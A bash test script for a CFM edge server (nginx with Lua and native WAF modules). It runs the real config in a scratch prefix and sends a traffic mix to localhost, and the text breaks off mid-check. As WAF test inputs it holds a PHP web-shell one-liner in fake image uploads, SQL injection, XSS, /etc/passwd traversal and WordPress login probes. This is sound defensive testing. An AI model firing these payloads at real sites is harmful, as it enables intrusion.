#!/bin/bash
# cfm-conf.sh — run CFM's REAL edge config and Lua on an installed cfm-edge.
#
#   tests/cfm-conf.sh /path/to/cfm-checkout
#
# This is the contract between the two repos: when CFM adds a directive, a
# module or a Lua dependency the edge does not have, THIS fails, not a node.
#
#   1. render cfm's configs/cfm-edge.conf (the config the package runs on
#      every node; configs/openresty.conf on a cfm checkout older than it) into
#      a scratch prefix (paths only: /etc/cfm-edge, /var/log/cfm-edge,
#      /usr/local/openresty/nginx, /var/lib/cfm, /var/cache/nginx are moved;
#      `user cfm` becomes nobody and its group; a pid line in the prefix is
#      added where the config leaves the pid to the package; nothing else is
#      edited) and `-t` it;
#   2. start it and send HTTP (9080) and HTTPS (9043, h2) requests through
#      cfm.lua; the CFM daemon is absent, so this proves the Lua LOADS and runs
#      its fail paths, not what it decides; then a traffic mix (WAF payloads,
#      huge headers, odd methods, uploads, raw HTTP/1.x) that must all be
#      answered;
#   3. `require` every configs/lua module inside real nginx (the same
#      "LuaJIT require smoke-test of all modules" CFM's release checklist asks).
#
# In the ASan build (CFM_EDGE_ASAN=1) any ASan report fails the run (asan.sh).
#
# Run as root where 9080/9043/9097 are free. Never touches /etc/cfm-edge or
# /var/lib/cfm.
set -euo pipefail
unset http_proxy https_proxy HTTP_PROXY HTTPS_PROXY ALL_PROXY all_proxy

CFM="${1:?usage: $0 /path/to/cfm-checkout}"
BIN="${BIN:-/usr/sbin/cfm-edge}"
# cfm-edge.conf is what adopted nodes run (CFM's source since 2026-12-13, when
# it dropped OpenResty); openresty.conf only for a cfm checkout without it.
if [ -z "${CONF_SRC:-}" ]; then
    CONF_SRC="$CFM/configs/cfm-edge.conf"
    [ -f "$CONF_SRC" ] || CONF_SRC="$CFM/configs/openresty.conf"
fi
[ -f "$CONF_SRC" ] || { echo "no $CONF_SRC" >&2; exit 2; }

fail=0
ok()   { printf '  ok    %s\n' "$*"; }
bad()  { printf '  FAIL  %s\n' "$*"; fail=1; }
check(){ local d="$1"; shift; if "$@" >/dev/null 2>&1; then ok "$d"; else bad "$d"; fi; }

# `user nobody;` alone means group nobody: EL has it, Debian / Ubuntu do not.
NOBODY_GROUP="$(id -gn nobody 2>/dev/null || echo nobody)"

R="$(mktemp -d /tmp/cfm-edge-cfmconf.XXXXXX)"
stop_all() {   # and wait for both masters to go: their workers' ASan reports are written by then
    "$BIN" -p "$R" -c "$R/conf/nginx.conf" -s stop >/dev/null 2>&1 || true
    "$BIN" -p "$R/req" -c "$R/req/nginx.conf" -s stop >/dev/null 2>&1 || true
    if [ -s "$R/wxd/nginx.pid" ]; then "$BIN" -p "$R/wxd/" -c "$R/wxd/nginx.conf" -s stop >/dev/null 2>&1 || true; fi
    for _ in $(seq 1 50); do [ -s "$R/logs/nginx.pid" ] || [ -s "$R/req/logs/nginx.pid" ] || break; sleep 0.1; done
}
# ASan reports live in $R: printed before it goes, on every exit (asan.sh).
trap 'stop_all; asan_check >/dev/null || true; rm -rf "$R"' EXIT
mkdir -p "$R"/{conf,logs,lua-legacy,cache,lib/lua,lib/nginx,lib/certs/selfsigned,req/logs}
chmod 0755 "$R"
# The ASan build (CFM_EDGE_ASAN=1): any ASan report fails the run (asan.sh);
# a worker it stops logs "exited on signal", an [alert] the checks below fail.
# shellcheck source=tests/asan.sh
. "$(dirname "$0")/asan.sh"
asan_setup "$BIN" "$R"
# Which rules of CFM's file this engine may leave out (NATIVE-WAF.md).
# shellcheck source=tests/waf-tolerance.sh
. "$(dirname "$0")/waf-tolerance.sh"

cp -p "$CFM"/configs/lua/*.lua "$R/lib/lua/"
# The Lua names a few daemon-written files by absolute path (the sslcollector
# token): point the copies at the scratch prefix too, and stand in for the
# daemon's token so sslcollector loads and the TLS path can be exercised.
sed -i "s#/var/lib/cfm/#$R/lib/#g" "$R"/lib/lua/*.lua
printf 'return "%s"\n' "$(head -c 32 /dev/urandom | od -An -tx1 | tr -d ' \n')" >"$R/lib/lua/cfm_token.lua"
cp -p "$CFM"/configs/trusted_proxies.conf "$CFM"/configs/challenge_waf_bypass.conf "$R/conf/"
cp -p /etc/cfm-edge/mime.types "$R/conf/"
# A visitor who is not this node (127/8 passes before the clearance is asked for): what
# 127.0.0.77 sends is of the address it names, as from Cloudflare.
echo 'set_real_ip_from 127.0.0.77;' >>"$R/conf/trusted_proxies.conf"
# Rendered by the daemon (DNAT on). Here one listener on a panel port: it says
# which fingerprints CFM's readers get there (below, "the panel ports").
cat >"$R/conf/cfm-panel-listeners.conf" <<EOF
server {
    listen 127.0.0.1:12083 ssl;
    ssl_certificate $R/lib/certs/selfsigned/fullchain.pem;
    ssl_certificate_key $R/lib/certs/selfsigned/privkey.pem;
    access_log off;
    location / { content_by_lua_block {
        ngx.say(require("cfm_tlsfp").ja4() or "none", " ", ngx.var.cfm_ja4 or "none")
    } }
    # as the rendered ones read the tls_fp tuple
    location = /__cfm_verify { content_by_lua_block { require("cfm_tlsfp").stamp() require("cfm_tlsfp").value() ngx.say(ngx.req.get_headers()["x-cfm-tls"] or "none") } }
}
EOF
openssl req -x509 -newkey rsa:2048 -nodes -days 2 -subj "/CN=cfm-edge-selftest" \
    -keyout "$R/lib/certs/selfsigned/privkey.pem" -out "$R/lib/certs/selfsigned/fullchain.pem" >/dev/null 2>&1
chmod -R a+rX "$R/lib" "$R/conf"

sed -e "s#/etc/cfm-edge/#$R/conf/#g" \
    -e "s#/var/log/cfm-edge/#$R/logs/#g" \
    -e "s#/usr/local/openresty/nginx/conf/#$R/conf/#g" \
    -e "s#/usr/local/openresty/nginx/logs/#$R/logs/#g" \
    -e "s#/usr/local/openresty/nginx/lua/#$R/lua-legacy/#g" \
    -e "s#/var/lib/cfm/#$R/lib/#g" \
    -e "s#/run/cfm/#$R/spare/#g" \
    -e "s#/var/cache/nginx/#$R/cache/#g" \
    -e "s#^user cfm;#user nobody $NOBODY_GROUP;#" \
    "$CONF_SRC" >"$R/conf/nginx.conf"
# cfm-edge.conf has no pid line (the package's compiled --pid-path, its unit's
# PIDFile=, owns it): without one here the test master would write the LIVE
# pid file. Put it in the prefix, where the start/stop below look for it.
if ! grep -qE '^[[:space:]]*pid[[:space:]]' "$R/conf/nginx.conf"; then
    sed -i "0,/^user /s#^user .*#&\npid $R/logs/nginx.pid;#" "$R/conf/nginx.conf"
fi
grep -qE "^[[:space:]]*pid[[:space:]]+$R/logs/nginx\.pid;" "$R/conf/nginx.conf" \
    || { bad "the test config's pid is not in the scratch prefix"; grep -nE '^[[:space:]]*pid' "$R/conf/nginx.conf"; exit 1; }

echo "== cfm config ($(basename "$CONF_SRC")) on $("$BIN" -v 2>&1)"
left="$(grep -nE '/usr/local/openresty|/etc/angie|/etc/cfm-edge|/var/log/cfm-edge|/var/lib/cfm/|/var/lib/cfm-edge|/run/' "$R/conf/nginx.conf" | grep -vE '^\s*[0-9]+:\s*#' || true)"
# A live path left in the config would make -t read (or miss) THIS host's file:
# map every new prefix in the sed above instead.
if [ -n "$left" ]; then bad "CFM config names live paths the test does not map:"; echo "$left" | sed 's/^/        /'; exit 1; fi
# The uploads (below): the policy's own path is the live one, so the directive names another. (A CFM whose Lua does not
# hand them over to cfm-edge has nothing to check.)
UP=""
if grep -q cfm_upload_v1 "$R/lib/lua/cfm_clamav.lua"; then
    UP="$R/lib/nginx/uploads"; mkdir -p "$UP" "$R/lib/nginx/client_body_temp"; chmod a+rx "$R/lib/nginx"
    chown nobody "$UP" "$R/lib/nginx/client_body_temp"
    printf 'cfm-uploads 1\ndir %s\nmax 104857600\nall scan\nhost off.example.com off\nend\n' "$UP" >"$UP.conf"; chmod a+r "$UP.conf"
    sed -i "0,/^http {/s##http {\n    cfm_uploads $UP.conf;#" "$R/conf/nginx.conf"
    grep -q "^    cfm_uploads " "$R/conf/nginx.conf" || bad "the test's cfm_uploads line is not in CFM's config"
fi
# ngx_cfm is in every build. First CFM's config as most nodes run it, the
# module in and cfm_body off everywhere: -t, a start, and requests with
# bodies, answered. The drop-in is there WITHOUT its `cfm_body on;` (its log
# lines only), so the empty facts log proves the variable stays empty off. Then with the module ON,
# through the operator's drop-in exactly as modules/ngx_cfm/README.md writes
# it, which CFM's config includes as cfm-body.con[f], for everything below. A
# CFM config without that include could never turn the module on: fail. A
# binary without the module fails too.
NGX_CFM=0
# Phase 4c step B (NATIVE-CERTS.md): CFM's config holds the store's directive
# itself, own=on with no Lua behind it, instead of including a drop-in.
CERTS_SHIPPED=0
if grep -qE "^[[:space:]]*cfm_certs_shadow[[:space:]]+$R/lib/sslcollector/dump\.json[[:space:]][^;#]*own=on([[:space:]][^;#]*)?;" "$R/conf/nginx.conf"; then CERTS_SHIPPED=1
elif grep -qE '^[[:space:]]*cfm_certs_shadow[[:space:]]' "$R/conf/nginx.conf"; then
    bad "CFM's config has a cfm_certs_shadow line this test does not know: its certificate checks would not run"
elif ! grep -qE "^[[:space:]]*include[[:space:]]+$R/conf/cfm-certs\.con\[f\];" "$R/conf/nginx.conf" && ! grep -q ssl_certificate_by_lua "$R/conf/nginx.conf"; then
    bad "CFM's config has no certificate store at all, neither cfm-edge's nor the Lua's"
fi
if ! grep -q 'modules/ngx_cfm' <<<"$("$BIN" -V 2>&1)"; then
    bad "the binary has no ngx_cfm (every build has it)"
else
    NGX_CFM=1
    if grep -qE "^[[:space:]]*include[[:space:]]+$R/conf/cfm-body\.con\[f\];" "$R/conf/nginx.conf"; then
        cat >"$R/conf/cfm-body.conf" <<EOF
log_format cfm_body '\$time_iso8601 \$remote_addr \$host \$request_method \$request_uri \$cfm_body_facts';
map \$cfm_body_facts \$cfm_body_log { "" 0; default 1; }
access_log $R/logs/body_facts.log cfm_body if=\$cfm_body_log;
EOF
        if "$BIN" -p "$R" -c "$R/conf/nginx.conf" -t 2>"$R/t.out"; then ok "ngx_cfm off: -t on the real CFM config"; else
            bad "ngx_cfm off: -t on the real CFM config"; cat "$R/t.out"; exit 1; fi
        "$BIN" -p "$R" -c "$R/conf/nginx.conf"
        for _ in $(seq 1 50); do [ -s "$R/logs/nginx.pid" ] && break; sleep 0.1; done
        check "ngx_cfm off: started" test -s "$R/logs/nginx.pid"
        { head -c 65536 /dev/zero | tr '\0' 'A'; printf '<?php system($_GET[c]); ?>'; } >"$R/off.jpg"
        off_codes=""
        for p in 9080 9043; do
            off_codes="$off_codes $(curl -sk -o /dev/null -w '%{http_code}' --resolve example.com:$p:127.0.0.1 \
                -F "f=@$R/off.jpg;filename=a.jpg;type=image/jpeg" "$( [ $p = 9043 ] && echo https || echo http )://example.com:$p/upload" || true)"
            off_codes="$off_codes $(curl -sk -o /dev/null -w '%{http_code}' --resolve example.com:$p:127.0.0.1 \
                -H 'Transfer-Encoding: chunked' --data-binary "@$R/off.jpg" "$( [ $p = 9043 ] && echo https || echo http )://example.com:$p/upload" || true)"
        done
        echo "  ngx_cfm off: uploads answered:$off_codes"
        check "ngx_cfm off: every upload answered" bash -c "[[ '$off_codes' =~ ^(\ [1-5][0-9][0-9]){4}$ ]]"
        "$BIN" -p "$R" -c "$R/conf/nginx.conf" -s stop >/dev/null 2>&1 || true
        for _ in $(seq 1 50); do [ -s "$R/logs/nginx.pid" ] || break; sleep 0.1; done
        check "ngx_cfm off: stopped" test ! -s "$R/logs/nginx.pid"
        check "ngx_cfm off: the facts log was opened" test -e "$R/logs/body_facts.log"
        check "ngx_cfm off: and stayed empty (no facts with cfm_body off)" test ! -s "$R/logs/body_facts.log"
        cat >"$R/conf/cfm-body.conf" <<EOF
cfm_body on;
log_format cfm_body '\$time_iso8601 \$remote_addr \$host \$request_method \$request_uri \$cfm_body_facts';
map \$cfm_body_facts \$cfm_body_log { "" 0; default 1; }
access_log $R/logs/body_facts.log cfm_body if=\$cfm_body_log;
EOF
        ok "ngx_cfm: the README's drop-in is in place (cfm-body.con[f])"
    else
        bad "ngx_cfm build, but CFM's config has no include of /etc/cfm-edge/cfm-body.con[f]: the module could never be turned on"
    fi
    # The certificate store's shadow drop-in, as the canaries carry it (its
    # two zones next to every zone of CFM's config), on a file that is not
    # there: it says so at warn and keeps nothing loaded. A CFM config
    # without the include runs as before (an older CFM).
    if grep -qE "^[[:space:]]*include[[:space:]]+$R/conf/cfm-certs\.con\[f\];" "$R/conf/nginx.conf"; then
        echo "cfm_certs_shadow $R/no-sslcollector/dump.json;" >"$R/conf/cfm-certs.conf"
        ok "ngx_cfm: the certificate store's shadow drop-in is in place (cfm-certs.con[f])"
    elif [ "$CERTS_SHIPPED" = 1 ]; then
        # no file for it yet: a new node before the daemon's first snapshot
        ok "ngx_cfm: CFM's config has the certificate store itself (own=on)"
    else
        echo "  note: CFM's config has no include of /etc/cfm-edge/cfm-certs.con[f] (an older CFM): the store's drop-in not tried"
    fi
    # The native WAF engine (NATIVE-WAF.md): CFM's drop-in as `cfm edge waf
    # on` writes it, on CFM's own rules file, so this binary's engine loads
    # every rule CFM ships (checked on the -t below). A CFM without the
    # include or the file runs as before (an older CFM).
    WAF_RULES=""
    if grep -qE "^[[:space:]]*include[[:space:]]+$R/conf/cfm-waf\.con\[f\];" "$R/conf/nginx.conf" \
        && [ -f "$CFM/configs/cfm-waf.rules" ]; then
        cp -p "$CFM/configs/cfm-waf.rules" "$R/conf/cfm-waf.rules"
        # the drop-in as CFM writes it, plus a log of $cfm_waf_hits for the
        # checks below (positive evidence: the engine's own line)
        cat >"$R/conf/cfm-waf.conf" <<EOF
cfm_waf_rules $R/conf/cfm-waf.rules;
log_format cfm_waf_t '\$request_method \$request_uri \$cfm_waf_hits';
map \$cfm_waf_hits \$cfm_waf_t_log { "" 0; default 1; }
access_log $R/logs/waf_hits.log cfm_waf_t if=\$cfm_waf_t_log;
EOF
        WAF_RULES=1
        ok "ngx_cfm: the native WAF engine's drop-in is in place (cfm-waf.con[f], CFM's rules)"
    else
        echo "  note: CFM's config has no include of /etc/cfm-edge/cfm-waf.con[f] or no configs/cfm-waf.rules (an older CFM): the native WAF engine not tried"
    fi
    # The country and ASN table (NATIVE-GEO.md): CFM's drop-in as `cfm edge
    # geo on` writes it, on a table CFM's own code made (the fixture its tests
    # pin). Read back below through CFM's Lua. A CFM without the include or
    # the Lua's half runs as before (an older CFM).
    GEO=""
    if grep -qE "^[[:space:]]*include[[:space:]]+$R/conf/cfm-geo\.con\[f\];" "$R/conf/nginx.conf" \
        && [ -f "$CFM/configs/lua/cfm_native.lua" ]; then
        geo_table="$CFM/internal/edgegeo/testdata/both.bin"
        if [ -f "$geo_table" ]; then
            install -m 0644 "$geo_table" "$R/lib/edge-geo.bin"
            # shellcheck disable=SC2016  # nginx's variable
            printf 'cfm_geo_table %s;\nmap 1 $cfm_geo_native { default on; }\n' "$R/lib/edge-geo.bin" >"$R/conf/cfm-geo.conf"
            GEO=1
            ok "ngx_cfm: the country and ASN table's drop-in is in place (cfm-geo.con[f], a table of CFM's)"
        else
            bad "ngx_cfm: CFM reads the country and ASN table, but has no internal/edgegeo/testdata/both.bin"
        fi
    else
        echo "  note: CFM's config has no include of /etc/cfm-edge/cfm-geo.con[f] (an older CFM): the table not tried"
    fi
    # The edge tables (NATIVE-TABLES.md): the file both repositories' tests have, and
    # a second, newer one for the place of the spare.
    TAB=""
    if grep -qE "^[[:space:]]*cfm_tables[[:space:]]+$R/lib/edge-tables\.bin[[:space:]]+spare=$R/spare/edge-tables\.bin;" "$R/conf/nginx.conf"; then
        tab_file="$CFM/scripts/tests/fixtures/edge_tables.bin"
        if [ -f "$tab_file" ]; then
            # shellcheck source=tests/tables-at.sh
            . "$(dirname "$0")/tables-at.sh"
            mkdir -p "$R/spare"; chmod 0755 "$R/spare"
            tab_at "$(date +%s)" "$R/lib/edge-tables.bin"
            TAB=1
            ok "ngx_cfm: the edge tables are in place (CFM's file)"
        else
            bad "ngx_cfm: CFM reads the edge tables, but has no scripts/tests/fixtures/edge_tables.bin"
        fi
    else
        bad "ngx_cfm: CFM's config does not have cfm_tables with its spare (NATIVE-TABLES.md, T4)"
    fi
    # The Site Cache's policies (NATIVE-CACHE.md): one host with both tiers on.
    SC=""
    if grep -qE "^[[:space:]]*cfm_cache_policy[[:space:]]+$R/lib/site-cache\.policy[[:space:]]+spare=$R/spare/site-cache\.policy;" "$R/conf/nginx.conf"; then
        # sc_put NUMBER VERSION [LIFETIME [A PURGED PATH'S LINE]]
        sc_put() {
            local about rows
            about="$1 $(date +%s)"; rows="$(printf 'h example.com %s 1 %s 0\n%send 1' "$2" "${3:-60}" "${4:+$4$'\n'}")"
            printf 'CFMCACHE1 %s %s\n%s\n' "$about" "$(printf '%s\n%s\n' "$about" "$rows" | openssl dgst -sha256 -r | cut -d' ' -f1)" "$rows" >"$R/lib/site-cache.new"
            chmod 0644 "$R/lib/site-cache.new"; mv "$R/lib/site-cache.new" "$R/lib/site-cache.policy"
        }
        sc_put 1 1758585600001
        SC=1
        ok "ngx_cfm: the Site Cache's policies are in place"
    else
        bad "ngx_cfm: CFM's config does not have cfm_cache_policy with its spare (NATIVE-CACHE.md)"
    fi
    # What is excluded from the WAF (NATIVE-WAF-EXCLUDES.md); a CFM from before it has no such line.
    WX=""
    if grep -qE "^[[:space:]]*cfm_waf_excludes[[:space:]]+$R/lib/waf-excludes\.policy[[:space:]]+spare=$R/spare/waf-excludes\.policy([[:space:]]|;)" "$R/conf/nginx.conf"; then
        WX=1
        wx_put() {   # <content number> <rows>
            local about; about="$1 $(date +%s)"
            printf 'CFMEXCL1 %s %s\n%s\n' "$about" "$(printf '%s\n%s\n' "$about" "$2" | openssl dgst -sha256 -r | cut -d' ' -f1)" "$2" >"$R/lib/waf-excludes.new"
            chmod 0644 "$R/lib/waf-excludes.new"; mv "$R/lib/waf-excludes.new" "$R/lib/waf-excludes.policy"
        }
        wx_rows="$(printf "e path rules 0 1 1 0 0 /excluded/\nr 104\ns example.com\ne path all 0 0 0 0 0 /off/\ne path all 0 0 0 0 0 /only-here/\ne path rules 0 1 0 1 0 /greeks/\nr 104\nc GR\ne host critical 0 0 1 0 0 owner.example.com\ns owner.example.com\nend 5")"
        wx_put 1 "$wx_rows"
        ok "ngx_cfm: the WAF's excludes are in place"
    elif grep -qE '^[[:space:]]*cfm_waf_excludes[[:space:]]' "$R/conf/nginx.conf"; then
        bad "ngx_cfm: CFM's config has a cfm_waf_excludes line this test does not know: it would not be checked"
    elif [ -f "$CFM/configs/lua/cfm_waf_excluded.lua" ]; then
        bad "ngx_cfm: CFM's Lua asks cfm-edge what is excluded, and its config has no cfm_waf_excludes line"
    fi
    # The sites that offer HTTP/3 (NATIVE-FLOW.md, "Step 6"); a CFM from before it has a Lua for them (cfm_h3_config.lua).
    H3=""
    if grep -qE "^[[:space:]]*cfm_http3[[:space:]]+$R/lib/http3\.policy[[:space:]]+spare=$R/spare/http3\.policy([[:space:]]|;)" "$R/conf/nginx.conf"; then
        H3=1
        h3_put() {   # <content number> <rows>
            local about; about="$1 $(date +%s)"
            printf 'CFMHTTP31 %s %s\n%s\n' "$about" "$(printf '%s\n%s\n' "$about" "$2" | openssl dgst -sha256 -r | cut -d' ' -f1)" "$2" >"$R/lib/http3.new"
            chmod 0644 "$R/lib/http3.new"; mv "$R/lib/http3.new" "$R/lib/http3.policy"
        }
        h3_put 1 $'h example.com\nh *.h3.example.com\nend 2'
        ok "ngx_cfm: the sites with HTTP/3 are in place"
    elif [ ! -f "$CFM/configs/lua/cfm_h3_config.lua" ]; then
        bad "ngx_cfm: CFM has no Lua for HTTP/3's header, and its config no cfm_http3 line that this test knows"
    fi
fi
if "$BIN" -p "$R" -c "$R/conf/nginx.conf" -t 2>"$R/t.out"; then ok "-t on the real CFM config"; else
    bad "-t on the real CFM config"; cat "$R/t.out"; exit 1; fi
if [ -n "${WAF_RULES:-}" ]; then
    # The line `cfm edge waf on` reads: every rule CFM ships loads here, but
    # one whose engine_min is above this binary's engine (a CFM newer than
    # this cfm-edge: expected, it does not run). waf-tolerance.sh.
    wl="$(grep -o 'ngx_cfm: cfm_waf_rules .*' "$R/t.out" | head -1 || true)"
    echo "  ${wl:-no load line}"
    if wl_bad="$(waf_tolerance "$R/conf/cfm-waf.rules" "$wl")"; then
        ok "native WAF: -t prints the load line, every rule of CFM's file this engine is for loaded"
    else
        bad "native WAF: the load line is not right for CFM's file: $wl_bad"
    fi
    # And that check on this binary's own lines: a rule for a later engine is
    # let pass, whatever reason the engine gives (engine 1: "unknown field
    # legs"); the same rule claiming this engine is not; both hold in a line
    # nginx cut.
    wl_e="$(grep -oE ' engine=[0-9]+ ' <<<"$wl" | grep -oE '[0-9]+' || echo 0)"
    mkdir -p "$R/tol"
    tol_rule() {   # <id> <engine_min>: a rule no engine up to this one can run
        printf '{"id": %d, "rev": 1, "engine_min": %d, "phase": "body", "legs": [{"tag": "T%d", "where": [{"t": "raw"}], "head": 2048, "match": [{"op": "pm", "v": ["<?php"]}]}], "field_no_engine_has": 1}' "$1" "$2" "$1"
    }
    tol_line() {   # stdin: the rules after one this engine runs; its load line
        { printf '{"version": 1, "engine_min": 1, "window": 32768, "rules": [\n{"id": 416, "rev": 1, "tag": "BODY_IS_", "engine_min": 1, "phase": "body", "where": [{"t": "raw_head"}], "match": [{"op": "check", "v": "php_file_start"}]}'
          cat; printf '\n]}\n'; } >"$R/tol/t.rules"
        printf 'pid %s/tol/nginx.pid;\nerror_log %s/tol/error.log warn;\nevents {}\nhttp { cfm_waf_rules %s/tol/t.rules; }\n' "$R" "$R" "$R" >"$R/tol/nginx.conf"
        "$BIN" -p "$R/tol" -c "$R/tol/nginx.conf" -t 2>&1 | grep -o 'ngx_cfm: cfm_waf_rules .*' | head -1
    }
    tol() {   # <what> <pass|the refusal's text> <regex the line must match>, the rules on stdin
        local line out
        line="$(tol_line || true)"
        if ! [[ "$line" =~ $3 ]]; then bad "native WAF, tolerance: $1: the line is not the case: ${line:-none}"; return; fi
        if out="$(waf_tolerance "$R/tol/t.rules" "$line")"; then
            if [ "$2" = pass ]; then ok "native WAF, tolerance: $1: accepted"; else bad "native WAF, tolerance: $1: accepted: $line"; fi
        elif [ "$2" != pass ] && [[ "$out" == *"$2"* ]]; then ok "native WAF, tolerance: $1: refused ($out)"
        else bad "native WAF, tolerance: $1: $out"; fi
    }
    tol "a rule with legs for engine $((wl_e + 1))" pass ' loaded=1 not_loaded=402:' \
        <<<", $(tol_rule 402 $((wl_e + 1)))"
    tol "the same rule for engine $wl_e, left out" "rule 402 left out" ' loaded=1 not_loaded=402:' \
        <<<", $(tol_rule 402 "$wl_e")"
    # 80 rules left out: the line ends before the last of them
    newer="$(for i in $(seq 9001 9080); do printf ', '; tol_rule "$i" $((wl_e + 1)); done)"
    tol "80 rules for a later engine, the line cut" pass ' loaded=1 not_loaded=9001:' <<<"$newer"
    if grep -q '9080:' <<<"$(tol_line <<<"$newer")"; then bad "native WAF, tolerance: nginx no longer cuts a line of 80 rules left out: use more"; fi
    tol "one of this engine's past the cut" "loaded=1, the file has 2 rules" ' loaded=1 not_loaded=9001:' \
        <<<"$newer, $(tol_rule 402 "$wl_e")"
fi

"$BIN" -p "$R" -c "$R/conf/nginx.conf"
for _ in $(seq 1 50); do [ -s "$R/logs/nginx.pid" ] && break; sleep 0.1; done
check "started" test -s "$R/logs/nginx.pid"

code80="$(curl -s -o /dev/null -w '%{http_code}' -H 'Host: example.com' http://127.0.0.1:9080/ || true)"
code443="$(curl -sk -o /dev/null -w '%{http_code} %{http_version}' --http2 --resolve example.com:9043:127.0.0.1 https://example.com:9043/ || true)"
echo "  http  :9080 -> $code80"
echo "  https :9043 -> $code443"
check "HTTP answered through cfm.lua" bash -c "[[ '$code80' =~ ^[1-5][0-9][0-9]$ ]]"
check "HTTPS/h2 answered through cfm.lua" bash -c "[[ '$code443' =~ ^[1-5][0-9][0-9]\ 2$ ]]"
# A traffic mix through CFM's whole request path (cfm.lua, the WAF, the
# challenge and cache locations), on HTTP/1.1 and h2: what a node sees in an
# hour, in a few dozen requests. Each must get an answer (000 = the worker
# closed the connection: a crash, which the [alert] check below also fails);
# the codes themselves are the daemon-less fail paths and are not checked.
# In the ASan build (CFM_EDGE_ASAN=1) this is what ASan watches.
mix_fail=""
mix() {   # mix <label> <curl args...>
    local label="$1" code; shift
    code="$(curl -sk -o /dev/null -w '%{http_code}' --max-time 10 "$@" || true)"
    [[ "$code" =~ ^[1-5][0-9][0-9]$ ]] || mix_fail="$mix_fail $label($code)"
}
long="$(head -c 6000 /dev/zero | tr '\0' 'a')"
cookie="c=$(head -c 6000 /dev/zero | tr '\0' 'b')"
hdrs=(); for i in $(seq 1 60); do hdrs+=(-H "X-Mix-$i: $i"); done
{ head -c 200000 /dev/zero | tr '\0' 'C'; } >"$R/big.bin"
printf '<?xml version="1.0"?><methodCall><methodName>system.multicall</methodName></methodCall>' >"$R/x.xml"
for p in 9080 9043; do
    if [ $p = 9043 ]; then u="https://example.com:$p"; v=(--http2); else u="http://example.com:$p"; v=(); fi
    r=(--resolve "example.com:$p:127.0.0.1" "${v[@]}")
    mix "sqli:$p"      "${r[@]}" "$u/?id=1%27%20OR%201%3D1--%20"
    mix "xss:$p"       "${r[@]}" "$u/search?q=%3Cscript%3Ealert(1)%3C/script%3E"
    mix "traverse:$p"  "${r[@]}" --path-as-is "$u/static/../../etc/passwd"
    mix "login:$p"     "${r[@]}" -d 'log=admin&pwd=x%27--' "$u/wp-login.php"
    mix "xmlrpc:$p"    "${r[@]}" -H 'Content-Type: text/xml' --data-binary "@$R/x.xml" "$u/xmlrpc.php"
    mix "longuri:$p"   "${r[@]}" "$u/$long"
    mix "headers:$p"   "${r[@]}" "${hdrs[@]}" -H "Cookie: $cookie" "$u/"
    mix "challenge:$p" "${r[@]}" "$u/__cfm_challenge?next=%2F"
    mix "verify:$p"    "${r[@]}" -d 'junk=1' "$u/__cfm_verify"
    mix "static:$p"    "${r[@]}" "$u/a/b/style.css?v=1"
    mix "image:$p"     "${r[@]}" -H 'Range: bytes=0-99' "$u/img/x.jpg"
    mix "head:$p"      "${r[@]}" -I "$u/"
    mix "options:$p"   "${r[@]}" -X OPTIONS "$u/"
    mix "propfind:$p"  "${r[@]}" -X PROPFIND "$u/dav/"
    mix "chunked:$p"   "${r[@]}" -H 'Transfer-Encoding: chunked' --data-binary "@$R/big.bin" "$u/upload"
    mix "php-ext:$p"   "${r[@]}" -F "f=@$R/x.xml;filename=a.php.jpg;type=image/jpeg" "$u/wp-admin/admin-ajax.php"
    mix "admin:$p"     "${r[@]}" -H 'Authorization: Basic YTpi' "$u/wp-admin/"
done
# Raw HTTP/1.x: no Host on 1.0, a bad Host, and an upload cut halfway (the
# client goes away mid-body).
raw() {   # raw <label> <bytes> [<status regex>]: the answer's first line must match
    local first=""
    if ! exec 3<>/dev/tcp/127.0.0.1/9080; then mix_fail="$mix_fail $1(no-connect)"; return 0; fi
    printf '%b' "$2" >&3 2>/dev/null || true
    first="$(timeout 2 head -n 1 <&3 2>/dev/null | tr -d '\r' || true)"
    exec 3>&- 3<&-
    [ -z "${3:-}" ] || [[ "$first" =~ $3 ]] || mix_fail="$mix_fail $1(${first:-none})"
}
raw nohost  'GET / HTTP/1.0\r\n\r\n' '^HTTP/1\.[01] [1-5][0-9][0-9] '
raw badhost 'GET / HTTP/1.1\r\nHost: \xff\xfe..\r\n\r\n' '^HTTP/1\.[01] [1-5][0-9][0-9] '
# Not /upload: its body would decode to php_tag and count in ngx_cfm's checks.
raw cut     'POST /cut HTTP/1.1\r\nHost: example.com\r\nContent-Length: 100000\r\nContent-Type: application/x-www-form-urlencoded\r\nConnection: close\r\n\r\na=1&b=%3C%3Fphp'
check "a traffic mix through CFM's config: every request answered${mix_fail:+ (not:$mix_fail)}" test -z "$mix_fail"

if [ -n "${WAF_RULES:-}" ]; then
    # Rule 416 through CFM's Lua: a PHP file posted raw to a *.php (cfm.lua reads
    # that body), and a plain one. The engine's answer is the only one there is. As a
    # visitor behind a proxy: CFM asks no WAF about a client on loopback.
    printf '<?php system($_GET["c"]); ?>' >"$R/raw.php"
    waf_codes=""
    for p in 9080 9043; do
        u="$([ $p = 9043 ] && echo https || echo http)://example.com:$p"
        for b in "@$R/raw.php" hello; do
            waf_codes="$waf_codes $(curl -sk -o /dev/null -w '%{http_code}' --max-time 10 --interface 127.0.0.77 -H 'CF-Connecting-IP: 203.0.113.9' --resolve example.com:$p:127.0.0.1 \
                -H 'Content-Type: application/octet-stream' --data-binary "$b" "$u/up.php" || true)"
        done
    done
    echo "  /up.php (http: PHP, plain; https: the same) ->$waf_codes"
    sleep 0.5
    sed 's/^/  hits  /' "$R/logs/waf_hits.log" 2>/dev/null | cut -c1-200
    # The engine read both bodies and answered. On the HTTP/1.1
    # listener: on :9043 (h2) this test's request to a *.php reaches no
    # origin before its body is read (the facts say partial=1 bytes=0), so
    # there is rightly no line there ("not reported").
    check "native WAF: the PHP file posted raw hit rule 416 (\$cfm_waf_hits)" \
        grep -qE '^POST /up\.php v=1 set=[0-9a-f]{12} done=1 .*416:PHP_FILE;t=raw_head;' "$R/logs/waf_hits.log"
    check "native WAF: the plain body hit nothing (done=1, no hit)" \
        grep -qE '^POST /up\.php v=1 set=[0-9a-f]{12} done=1$' "$R/logs/waf_hits.log"
    check "native WAF: CFM refuses the one and not the other" bash -c '[[ "$1" =~ ^\ 403\ 50[0-9]\  ]]' _ "$waf_codes"
    # what a worker says at its first request: it runs the rules on a request, all of them that
    # this engine is for (not_run=), and nothing it was asked went without an answer
    wr="$(grep -h 'kind=waf_request_native ' "$R"/logs/*.log || true)"
    if [ -z "$wr" ]; then
        bad "native WAF: no worker said which rules on a request it runs (kind=waf_request_native)"
    elif wr_bad="$(waf_not_run "$R/conf/cfm-waf.rules" "$wl" "$wr")"; then
        ok "native WAF: every rule on a request that this engine is for runs (kind=waf_request_native)"
    else
